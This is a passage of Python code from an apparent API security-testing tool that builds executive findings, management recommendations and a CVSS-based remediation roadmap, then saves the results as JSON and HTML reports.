            "business_impact": business_impact,
            "compliance_status": compliance_status,
            "recommendation_priority": recommendation_priority,
            "estimated_fix_time": estimated_fix_time,
            "key_findings": self.generate_key_findings(),
            "management_recommendations": self.generate_management_recommendations()
        }

    def generate_key_findings(self) -> List[str]:
        """Generate key findings for executive summary"""
        findings = []
        vulnerabilities = self.security_results["vulnerabilities"]
        
        if not vulnerabilities:
            findings.append("No significant security vulnerabilities identified in the tested API endpoints")
            findings.append("Application demonstrates good security practices")
            findings.append("Recommended to maintain current security measures")
            return findings
        
        # Group vulnerabilities by type
        vuln_types = {}
        for vuln in vulnerabilities:
            vuln_type = vuln.get('id', 'UNKNOWN')
            if vuln_type not in vuln_types:
                vuln_types[vuln_type] = []
            vuln_types[vuln_type].append(vuln)
        
        # Generate findings based on vulnerability types
        for vuln_type, vulns in vuln_types.items():
            count = len(vulns)
            severity = vulns[0].get('severity', 'Unknown')
            
            if vuln_type.startswith('AUTH'):
                findings.append(f"Authentication vulnerabilities identified ({count} instances) - {severity} risk")
            elif vuln_type.startswith('AUTHZ'):
                findings.append(f"Authorization control weaknesses found ({count} instances) - {severity} risk")
            elif vuln_type.startswith('INJECT'):
                findings.append(f"Injection vulnerabilities discovered ({count} instances) - {severity} risk")
            elif vuln_type.startswith('DATA'):
                findings.append(f"Data exposure issues identified ({count} instances) - {severity} risk")
            elif vuln_type.startswith('RATE'):
                findings.append(f"Rate limiting controls missing ({count} instances) - {severity} risk")
        
        # Add overall security posture assessment
        total_vulns = len(vulnerabilities)
        if total_vulns > 10:
            findings.append("Significant security improvements needed across multiple areas")
        elif total_vulns > 5:
            findings.append("Moderate security improvements required")
        else:
            findings.append("Limited security issues identified")
        
        return findings

    def generate_management_recommendations(self) -> List[str]:
        """Generate management-level recommendations"""
        recommendations = []
        summary = self.security_results["test_summary"]
        
        if summary["critical_vulnerabilities"] > 0:
            recommendations.append("Immediate security response team activation required")
            recommendations.append("Halt production deployments until critical issues are resolved")
            recommendations.append("Conduct emergency security review with development team")
        
        if summary["high_vulnerabilities"] > 0:
            recommendations.append("Prioritize high-risk vulnerability remediation in current sprint")
            recommendations.append("Implement enhanced security monitoring and alerting")
            recommendations.append("Consider third-party security audit")
        
        if summary["vulnerabilities_found"] > 0:
            recommendations.append("Integrate security testing into CI/CD pipeline")
            recommendations.append("Provide security training for development team")
            recommendations.append("Establish regular security testing schedule")
            recommendations.append("Implement code review process with security focus")
        
        # Always include general recommendations
        recommendations.extend([
            "Maintain regular security assessments and penetration testing",
            "Monitor industry security advisories and apply patches promptly",
            "Consider implementing Web Application Firewall (WAF)",
            "Establish incident response procedures for security events"
        ])
        
        return recommendations

    def generate_remediation_roadmap(self):
        """Generate prioritized remediation roadmap"""
        vulnerabilities = self.security_results["vulnerabilities"]
        
        if not vulnerabilities:
            self.security_results["remediation_roadmap"] = [{
                "phase": "Maintenance",
                "priority": "Low",
                "timeline": "Ongoing",
                "tasks": ["Continue regular security monitoring", "Maintain security best practices"],
                "resources_required": "Minimal",
                "success_criteria": "No new vulnerabilities introduced"
            }]
            return
        
        # Sort vulnerabilities by CVSS score (highest first)
        sorted_vulns = sorted(vulnerabilities, key=lambda x: x.get('cvss_score', 0), reverse=True)
        
        roadmap = []
        
        # Phase 1: Critical and High (0-30 days)
        critical_high = [v for v in sorted_vulns if v.get('cvss_score', 0) >= 7.0]
        if critical_high:
            phase1_tasks = []
            for vuln in critical_high:
                phase1_tasks.append(f"Fix {vuln['title']} at {vuln['endpoint']}")
                phase1_tasks.append(f"Implement {vuln.get('remediation', 'security controls')}")
            
            roadmap.append({
                "phase": "Phase 1 - Critical Response",
                "priority": "Critical",
                "timeline": "0-30 days",
                "tasks": phase1_tasks,
                "resources_required": "Full development team, security expert",
                "success_criteria": "All critical and high severity vulnerabilities resolved",
                "estimated_effort": f"{len(critical_high) * 2} person-days",
                "dependencies": "Security team availability, testing environment"
            })
        
        # Phase 2: Medium (30-90 days)
        medium = [v for v in sorted_vulns if 4.0 <= v.get('cvss_score', 0) < 7.0]
        if medium:
            phase2_tasks = []
            for vuln in medium:
                phase2_tasks.append(f"Address {vuln['title']} at {vuln['endpoint']}")
            
            phase2_tasks.extend([
                "Implement comprehensive input validation",
                "Enhance security monitoring and logging",
                "Update security documentation"
            ])
            
            roadmap.append({
                "phase": "Phase 2 - Security Hardening",
                "priority": "High",
                "timeline": "30-90 days",
                "tasks": phase2_tasks,
                "resources_required": "Development team, security review",
                "success_criteria": "All medium severity issues resolved, security controls enhanced",
                "estimated_effort": f"{len(medium) * 1} person-days",
                "dependencies": "Phase 1 completion, security policy updates"
            })
        
        # Phase 3: Low and Preventive (90-180 days)
        low = [v for v in sorted_vulns if v.get('cvss_score', 0) < 4.0]
        phase3_tasks = []
        
        if low:
            for vuln in low:
                phase3_tasks.append(f"Resolve {vuln['title']} at {vuln['endpoint']}")
        
        phase3_tasks.extend([
            "Implement automated security testing in CI/CD",
            "Conduct security training for development team",
            "Establish regular penetration testing schedule",
            "Review and update security policies",
            "Implement additional security monitoring"
        ])
        
        roadmap.append({
            "phase": "Phase 3 - Security Optimization",
            "priority": "Medium",
            "timeline": "90-180 days",
            "tasks": phase3_tasks,
            "resources_required": "Development team, training resources",
            "success_criteria": "Complete security posture improvement, preventive measures in place",
            "estimated_effort": f"{max(len(low), 5)} person-days",
            "dependencies": "Previous phases completion, management approval"
        })
        
        # Phase 4: Continuous Improvement (Ongoing)
        roadmap.append({
            "phase": "Phase 4 - Continuous Security",
            "priority": "Ongoing",
            "timeline": "Ongoing",
            "tasks": [
                "Regular security assessments",
                "Threat intelligence monitoring",
                "Security metrics and reporting",
                "Incident response readiness",
                "Security awareness programs"
            ],
            "resources_required": "Security team, automated tools",
            "success_criteria": "Maintain strong security posture, rapid threat response",
            "estimated_effort": "2-4 hours per week",
            "dependencies": "Established security processes"
        })
        
        self.security_results["remediation_roadmap"] = roadmap

    def save_security_report(self, output_dir: str = "./output") -> Dict[str, str]:
        """Save comprehensive security testing report in JSON and HTML formats"""
        os.makedirs(output_dir, exist_ok=True)
        timestamp = generate_timestamp()
        
        # Save JSON report
        json_filename = f"security_test_report_{timestamp}.json"
        json_path = os.path.join(output_dir, json_filename)
        
        with open(json_path, 'w') as f:
            json.dump(self.security_results, f, indent=2)
        
        # Generate enhanced HTML report
        html_filename = f"security_test_report_{timestamp}.html"
        html_path = os.path.join(output_dir, html_filename)
        
        html_generator = EnhancedSecurityReportGenerator()
        html_content = html_generator.generate_security_report(self.security_results)
        
        with open(html_path, 'w', encoding='utf-8') as f:
            f.write(html_content)
        
        self.logger.info(f"Enhanced security reports saved:")
        self.logger.info(f"JSON: {json_path}")
        self.logger.info(f"HTML: {html_path}")
        
        return {
            "json_report": json_path,
            "html_report": html_path
        }
